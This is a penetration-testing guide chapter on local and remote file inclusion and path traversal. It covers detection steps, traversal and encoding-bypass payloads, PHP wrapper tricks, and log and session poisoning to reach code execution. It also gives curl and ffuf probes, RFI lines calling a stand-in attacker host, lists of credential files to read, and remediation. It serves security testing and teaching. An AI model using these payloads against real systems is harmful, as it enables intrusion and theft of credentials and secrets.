# 08 — LFI, RFI, and Path Traversal

> **Level:** Zero → Research · **Impact:** File read → source/secrets → RCE via wrappers/logs/uploads → credential theft · **CWE-22 / CWE-23 / CWE-98 / CWE-36** · **OWASP A01 / A03**

---

## TL;DR

**Path traversal** lets you escape a directory using `../`. **LFI** (local file inclusion) makes the app *execute/include* a local file (often via `include`/template/render). **RFI** (remote file inclusion) makes it include a remote URL — rare today, RCE when `allow_url_include` is on. LFI rarely stops at `/etc/passwd`: source/config reads expose credentials, PHP wrappers (`php://filter`) read source, log/session poisoning turns include into RCE, and traversal in downloads reads SSH keys, `.env`, cloud configs. Fix: never build paths from raw input — map IDs to files, `realpath` + base-directory check, allowlists, disable remote includes.

---

## 1. First principles

### 1.1 Variants

| Bug | Mechanism | Typical sink |
|---|---|---|
| **Path traversal** | `../` escapes intended directory | File read/download, image serving, logs, archive extraction (Zip Slip) |
| **LFI** | Attacker-selected local path is included/rendered/executed | PHP `include/require`, template engines, language packs, and custom code that treats file contents as code |
| **RFI** | Attacker-selected URL is included | PHP `include` with `allow_url_include=1`, old `allow_url_fopen` + include |
| **Arbitrary file read** | Read any file, no code execution | Download endpoints, PDF generators, importers |
| **Arbitrary file write** | Write outside directory | Upload filename traversal, archive extraction, temp files |

### 1.2 Why it happens

```php
$page = $_GET['page'];
include("/var/www/app/pages/$page.php");   // LFI: ../../../../etc/passwd%00 (legacy) or wrappers
readfile("/var/www/uploads/" . $_GET['file']); // traversal: ../../../etc/passwd
```

- Concatenating user input into a filesystem path or include statement.
- Trusting `basename()` alone (some edge cases), stripping `../` once (bypass with `....//`), or checking after decoding inconsistently.
- Appending a suffix (`.php`) without accounting for wrappers/null bytes.
- Features that legitimately take paths: templates, themes, language files, document roots, backups, log viewers, image processors.
- Archive extraction without path validation (Zip Slip).

### 1.3 What is reachable

- **Linux:** `/etc/passwd`, `/etc/shadow` (usually root-only), `/etc/hosts`, `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/fd/*`, `/proc/self/maps`, `/proc/self/root/...`, `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/var/log/auth.log`, `/var/lib/php/sessions/sess_*`, `/tmp/*`, app source/config: `/var/www/html/.env`, `config.php`, `db.php`, `/home/<user>/.ssh/id_rsa`, `/home/<user>/.bash_history`, cloud config `/home/<user>/.aws/credentials`, `/run/secrets/...` (Docker/K8s), `/var/run/secrets/kubernetes.io/serviceaccount/token`.
- **Windows:** `C:\Windows\win.ini`, `C:\Windows\System32\drivers\etc\hosts`, `C:\Windows\repair\SAM` (legacy), app paths under `C:\inetpub\wwwroot\`, `C:\xampp\apache\logs\access.log`, `C:\Users\<user>\.ssh\id_rsa`, `web.config`.

---

## 2. Where it lives

| Surface | Parameter examples | Notes |
|---|---|---|
| Page/route loaders | `page`, `view`, `template`, `section`, `lang`, `include`, `file`, `path`, `doc`, `load` | Most likely include sink |
| Download/view endpoints | `download?file=`, `report?name=`, `attachment?id=`, `/files/...` | Traversal / arbitrary read |
| Image/media processors | avatar path, image resize, PDF export | May read files and return/process them |
| Language/theme/plugin selection | `lang=../../...`, `theme=` | Include primitive |
| Log viewers / admin tools | `log=`, `file=` | Read secrets, tokens |
| Backups/exports | filename parameters | Write/read |
| Archive extraction | ZIP/TAR upload | Zip Slip (filename `../../x`) |
| Template engines | user-selected layouts | Path traversal to secrets or SSTI ([10](10-ssti.md)) |
| Static file servers / proxies | path normalization bugs | `/static/..%2f` → app files |

---

## 3. Detection ladder

### Level 0 — Baseline

Pick a parameter and record a normal response (status, length, content-type). Compare against a nonexistent value and a traversal value.

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET/view?page=about"
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET/view?page=nonexistent-$RANDOM"
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET/view?page=../../../../etc/passwd"
```

### Level 1 — Basic traversal

```text
../../../../etc/passwd
..\..\..\..\windows\win.ini
/etc/passwd
```

If a prefix is prepended (`/var/www/pages/`), the `../` count must reach root. Add extra `../` (e.g., 8–12) to be safe.

If a suffix is appended (`.php`), prefer targets that satisfy it (`php://filter/convert.base64-encode/resource=index.php`, logs/session files stored with `.php`, `phar://uploads/x.jpg/test.php` inside an archive); null-byte truncation works only on legacy PHP (fixed in 5.3.4). See §7 for details.

### Level 2 — Encoding and filter bypass

Try if raw `../` blocked:

```text
..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
....//....//....//....//etc/passwd
..\/..\/..\/..\/etc/passwd
..%5c..%5c..%5c..%5cwindows%5cwin.ini
```

### Level 3 — Detect include sink (LFI vs read)

- If the response shows the **content** of `/etc/passwd` → arbitrary read/traversal (still strong).
- If the page structure changes, errors mention `include`/`require` (or the response is empty/HTML shell) → likely include. Test `php://filter/convert.base64-encode/resource=index.php` and decode.
- If mixed, inspect error messages: `failed to open stream`, `include():`, `require_once`.

### Level 4 — RFI and wrapper probing

- `?page=http://$COLLAB/test.txt` → callback means RFI possible (or SSRF).
- `?page=data://text/plain,test` / `php://input` / `expect://id` (expect rarely installed).
- `?page=php://filter/convert.base64-encode/resource=/etc/passwd` → base64 file read if include wrapper allowed.
- `?page=file:///etc/passwd`.

---

## 4. Exploitation ladder

### 4.1 Read files and find secrets

Start with harmless files (`/etc/hostname`), then source/config:

```text
.env, config.php, db.php, settings.py, application.yml, config.json, .git/config,
wp-config.php, /proc/self/environ, /proc/self/cmdline, /home/*/.ssh/id_rsa,
/var/run/secrets/kubernetes.io/serviceaccount/token
```

Read app source to find more bugs (SQLi, auth flaws, hardcoded keys). Use PHP filter to base64 source so it isn't executed.

### 4.2 PHP wrappers

Common PHP stream wrappers (work only where `include`/file functions allow them):

```text
php://filter/convert.base64-encode/resource=/var/www/html/index.php
php://filter/convert.base64-encode/resource=../config.php
php://filter/read=string.rot13/resource=index.php
php://input            (POST body read as code when allow_url_include=1)
data://text/plain,<...>  (requires allow_url_include=1)
expect://id             (requires expect extension; rare)
zip://uploads/shell.jpg#shell.php   (zip archive inside an uploaded file)
phar://uploads/file.jpg             (PHAR metadata: automatic on PHP < 8.0; PHP 8.0+ only via explicit getMetadata())
file:///etc/passwd
```

### 4.3 Log poisoning

If you can include a log file and your request data lands in it:

1. Send a request with the payload in `User-Agent` (or another header that access logs record verbatim). A benign approach logs a base64 string and includes the log through `php://filter/convert.base64-decode/resource=/var/log/apache2/access.log`, so the decoded bytes form the executable code.
2. Include `/var/log/apache2/access.log` (Debian) / `/var/log/httpd/access_log` (RHEL) / nginx equivalent.
3. Modern Apache logs raw bytes for `User-Agent`; older setups or front proxies may escape `<`/`>` or truncate long lines, so verify your marker appears intact in the log in a lab first.

Better approach for PHP filters: write a benign-looking base64 string in the User-Agent, include the log through `php://filter/convert.base64-decode/resource=/var/log/...` so the decoded log contains executable code. Confirm in your own lab before using on real authorized targets.

**Other poisoning targets:**

- SSH auth log (`/var/log/auth.log`) via username field (`ssh '<?php ... ?>'@host`), noisy.
- Mail logs, app logs (framework logs with request data).
- **PHP session files:** `/var/lib/php/sessions/sess_<PHPSESSID>` — set a session value (e.g., language/profile field) to the payload, then include the session file. Very reliable in labs/CTFs when the app stores user input in `$_SESSION`.
- **Temporary upload files:** include the temp file before it's deleted (race) — see [20](20-race-conditions.md).

### 4.4 `/proc/self` tricks

- `/proc/self/environ` — environment variables, sometimes secrets; passing payload via header requires CGI setups (old).
- `/proc/self/cmdline` — process args, paths, secrets.
- `/proc/self/fd/N` — open file descriptors (e.g., temp files, sockets); can bypass extension filters in some setups.
- `/proc/self/root/etc/passwd` — works when `open_basedir` allows `/proc`.
- `/proc/self/maps`, `/proc/self/cwd/...` (app directory without knowing absolute path).

### 4.5 PHP filter chains

`php_filter_chain_generator` (synacktiv) builds a chain of `convert.iconv.*` filters that turns `php://filter/.../resource=php://temp` into arbitrary code execution (RCE) when the include returns/outputs file content (even with no `allow_url_include`). Useful when you can include a wrapper but cannot write files/logs. Requires a vulnerable include with a deactivated filter convert chain; verify in lab.

### 4.6 PEARCMD (PHP `pearcmd.php`)

If `pearcmd.php` is on disk (`/usr/local/lib/php/pearcmd.php` on some images), including it lets you write files via `config-create`/`install` and then include the written file → RCE. Requires crafted query args (`+config-create+/&file=/tmp/../pearcmd.php&...`). Lab/known-version technique.

### 4.7 RFI

When `allow_url_include=1` (rare) and PHP includes remote URLs:

```text
?page=http://$ATTACKER/x.txt
```

Host executable code on your server and include it. Even without RCE, RFI callback proves SSRF/outbound reach; test with benign text first. Modern PHP defaults (`allow_url_include=Off`) make RFI uncommon.

### 4.8 Traversal to SSH/cloud/admin

Reading `/home/deploy/.ssh/id_rsa` or `.env` may give direct SSH/DB/cloud access. Chain to [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md). Only use credentials within scope and with permission; record exposure, rotate after.

---

## 5. Contexts and payloads (quick reference)

| Situation | Payload |
|---|---|
| No prefix/suffix | `../../../../etc/passwd` |
| Prefix `/var/www/html/pages/` | `../../../../etc/passwd` (count to root) |
| Suffix `.php` | `php://filter/convert.base64-encode/resource=index`; null byte only old PHP; path truncation old |
| `../` stripped once | `....//....//etc/passwd` |
| URL decode happens | `..%2f..%2fetc/passwd` or double `%252f` |
| Windows | `..\..\windows\win.ini`, `C:\Windows\win.ini` (absolute) |
| Wrapper include | `php://filter/convert.base64-encode/resource=/etc/passwd` |
| RFI | `http://$ATTACKER/x.txt` |
| PHAR | `phar://uploads/image.jpg` (PHP < 8.0: auto-deserializes metadata; PHP 8.0+: only via explicit `getMetadata()`) |
| ZIP | `zip://uploads/archive.zip#file.txt` |
| Logs | `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `C:\xampp\apache\logs\access.log` |
| Sessions | `/var/lib/php/sessions/sess_$PHPSESSID`, `/tmp/sess_$PHPSESSID` |
| Proc | `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/fd/3` |

---

## 6. Bypass matrix

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| `str_replace('../','')` once | Literal `../` | Nested sequence | `....//` → `../` after one removal |
| `basename()` | Directory traversal | Wrapper/absolute paths fail because `basename()` strips everything before the last `/`; look for other sinks that don't call `basename()`, or a later decode step that reintroduces separators | `index.php` (basename of a wrapper path; wrapper lost) |
| Regex blocks `../` only | Unix separators | Backslash, URL-encoded, mixed | `..\..\`, `%2e%2e%2f` |
| Blocks `/etc/passwd` | Specific file | Other files, wrappers, `/proc/self/root/etc/passwd` | `/etc/hostname` first |
| Region/extension filter | `file=` must end in `.php` | `php://filter` pointing at a `.php` resource, `phar://uploads/x.jpg/test.php`, log/session files in an allowed path; null-byte truncation only on legacy PHP | `php://filter/convert.base64-encode/resource=index.php` |
| Prefix + suffix | Absolute paths | Wrapper (`php://filter/resource=/etc/passwd`) ignores prefix | `php://filter/convert.base64-encode/resource=../../...` |
| `open_basedir` | Outside allowed dirs | `/proc/self/root`, uploaded files in allowed dirs, wrapper chains, read app source only | Depends on config |
| Null byte fixed (PHP 5.3.4+) | Null-terminated paths | Path truncation (>4096 chars) on old systems; wrappers | legacy only |
| Decodes once / strips once | encoded traversal | Double encoding when app decodes twice | `%252e%252e%252f` |
| `allow_url_include=0` | RFI | LFI chains instead (logs/sessions/php filter chain) | §4.5 |
| WAF blocks `../` and wrappers | Both | Look for alternative sinks (download, archive, template) or encodings | Test each parameter |

---

## 7. Blind, Windows, and edge cases

- **Blind LFI:** the response doesn't change. Detect via callbacks with `http://$COLLAB/` (RFI/SSRF), response-time differences (heavy files or `php://filter` chains), error side channels, and file-existence oracles (status/length differences). Use `php://filter` on known files to confirm the include.
- **Include with suffix:** e.g., `include($page . '.php')`. `php://filter` still works when the resource ends in `.php` (`php://filter/convert.base64-encode/resource=index.php`); pointing `resource=` at `../../etc/passwd` fails because the appended `.php` becomes part of the filename. Choose targets that satisfy the suffix (source files, logs/sessions stored with `.php`, `phar://uploads/x.jpg/test.php`), use path truncation only on old PHP, or switch sinks. Test the exact behavior in a lab.
- **Windows:** backslash escaping, drive letters, `C:\`, UNC paths (`\\host\share\`) can trigger SMB auth; trailing dots/spaces trimmed by Win32; 8.3 short names (`PROGRA~1`).
- **Archives (Zip Slip):** extraction paths like `../../../../var/www/html/shell.php`; check libraries that normalize vs not.
- **Symlink/hardlink tricks:** rarely directly applicable via remote input, but local privilege contexts (tar, zip) may matter.

---

## 8. Chains

| Step | Next | Impact |
|---|---|---|
| LFI file read | Read `.env`/config/keys | DB/cloud/SSH access |
| LFI → `/proc/self/environ` | App secrets, env tokens | Pivot to services |
| LFI → source code | Find SQLi/auth flaws/hardcoded keys | Wider compromise |
| LFI + log/session poisoning | Include executable payload | RCE |
| LFI + `php_filter_chain_generator` | Wrapper chain → code execution | RCE without uploads/logs |
| LFI + PHAR | Metadata deserialization (PHP < 8.0; PHP 8.0+ needs explicit `getMetadata()`) | POP chain → RCE |
| LFI + file read of K8s token | Kubernetes API | Cluster access |
| Traversal in download | SSH key/credentials | SSH login → host compromise |
| LFI → source → reset token logic | Auth bypass | ATO |

Full walkthrough: [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md). Deserialization via PHAR: [12](12-deserialization.md).

---

## 9. Real-world patterns

1. **Download endpoints** (`/download?file=`) are the most common traversal source, often with `Content-Disposition` returning the raw file.
2. **Language/theme selectors** are classic LFI: `index.php?lang=../../...`; modern frameworks map names to files, but custom code persists.
3. **Log files are readable by the web user on many default LAMP images** (permissions often `640 root:adm` on newer distros; check lab). Session files (`sess_*`) are usually readable by the web process and writable via session values — a frequent CTF and real-world path.
4. **`php://filter` is the workhorse** for source disclosure and, with filter chains, RCE.
5. **SSH keys / `.env` in home dirs** turn a read into infrastructure access; `.env` often contains DB and cloud keys.
6. **Kubernetes/Docker secrets** (`/var/run/secrets/...`, `/run/secrets/...`) turn LFI in a container into cluster/cloud access.
7. **RFI is rare** on modern PHP (`allow_url_include` off) but legacy apps and custom file includes in other languages (e.g., dynamic `require` in old Java/Python apps) can exhibit equivalent behavior.

---

## 10. Tooling

```bash
# Manual probes
curl -s "https://$TARGET/view?page=../../../../etc/passwd" | head
curl -s "https://$TARGET/view?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -50
curl -s -o /dev/null -w '%{http_code}\n' "https://$TARGET/view?page=http://$COLLAB/lfi-probe"

# ffuf parameter fuzzing (authorized, rate-limited)
ffuf -u "https://$TARGET/view?page=FUZZ" -w traversal-payloads.txt -rate 5 -t 2 -ac

# Filter chain RCE generator (lab / authorized only)
python3 php_filter_chain_generator.py --chain '<?php ... ?>'  # see synacktiv docs; do not paste raw webshell into chat/logs
```

- **Burp Suite** (Intruder/Repeater, scanner LFI checks), **LFI Suite** (desktop tool), **lfimap**, **kadimus** (old), **Fimap** (old), **php_filter_chain_generator**, **ffuf**, **Seclists LFI/traversal lists**, **Gopherus** (not LFI).
- **Wordlists:** `Seclists/Fuzzing/LFI/LFI-graceful-security-measure-filtering.txt`, `traversal.txt`, `/usr/share/wordlists`.

---

## 11. Remediation

1. **Do not accept file paths from users.** Map opaque IDs to server-side file names (`?file=42` → lookup table).
2. If paths must be accepted, normalize with `realpath()`/`os.path.realpath`/`Path.resolve()` and verify the result starts with the allowed base directory (canonicalized), then use a filename allowlist.
3. **Strip directory components** (`basename`/`Path.name`) and validate against an extension allowlist; don't rely on `basename` alone where wrappers apply.
4. **Disable remote includes/wrappers:** PHP `allow_url_include=0`, `allow_url_fopen=0` if not needed, restrict `open_basedir` to the web root, disable unused extensions (`expect`).
5. Serve user files via a controller that checks authorization and uses signed IDs/paths, not direct filesystem mapping.
6. **Validate archive entries** on extraction (reject `..`, absolute paths, symlinks escaping destination).
7. Harden log/session file permissions and store sessions outside web-readable paths; use framework session handlers.
8. Avoid exposing debug/error messages with paths; log full details server-side.
9. For templates/language packs, map keys to files; never include arbitrary user path.
10. WAF rules for traversal are a speed bump only; encoding bypasses are endless.

---

## 12. Checklist

- [ ] Enumerated path/file parameters across routes, APIs, downloads, previews, imports
- [ ] Baseline + negative control; traversal probes (Linux and Windows)
- [ ] Tested encoding variants and double encoding; identified filter behavior
- [ ] Distinguished LFI vs arbitrary read; tested `php://filter` on known source file
- [ ] Read `.env`/config/source/keys in authorized scope; redacted; stopped at minimum
- [ ] Tested wrappers (`php://filter`, `data://`, `php://input`, `zip://`, `phar://`, `expect://`)
- [ ] Tested log/session poisoning and `/proc/self` paths when include sink confirmed
- [ ] Tested RFI with harmless `$COLLAB` file
- [ ] Tested `open_basedir`/suffix/prefix limits and bypass options
- [ ] Chains documented; no out-of-scope host touched
- [ ] Cleanup: removed written files/test sessions; no persistence
- [ ] Report includes sink, payload, impact, and path-handling remediation

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — path traversal labs; file path traversal with absolute path, bypasses, validation of suffix; (LFI/RCE labs via wrappers in older labs/CTFs).
- **DVWA** (File Inclusion), **bWAPP** (LFI/RFI), **OWASP WebGoat**, **OWASP Juice Shop** (path traversal challenges), **HackTheBox/TryHackMe** LFI rooms.
- **PayloadsAllTheThings** — File Inclusion, Directory Traversal.
- OWASP WSTG-ATHZ / File Inclusion, OWASP Cheat Sheets (File Upload, Input Validation), PHP manual stream wrappers, `open_basedir`.
- **php_filter_chain_generator** (synacktiv) documentation; **lfimap**; **LFI Suite**.

**Next:** [09 Command and argument injection](09-command-injection.md) · [Chains: LFI → RCE](../chains/04-lfi-to-rce.md) · [Payload card](../payloads/lfi.md) · [File upload abuse](11-file-upload.md)
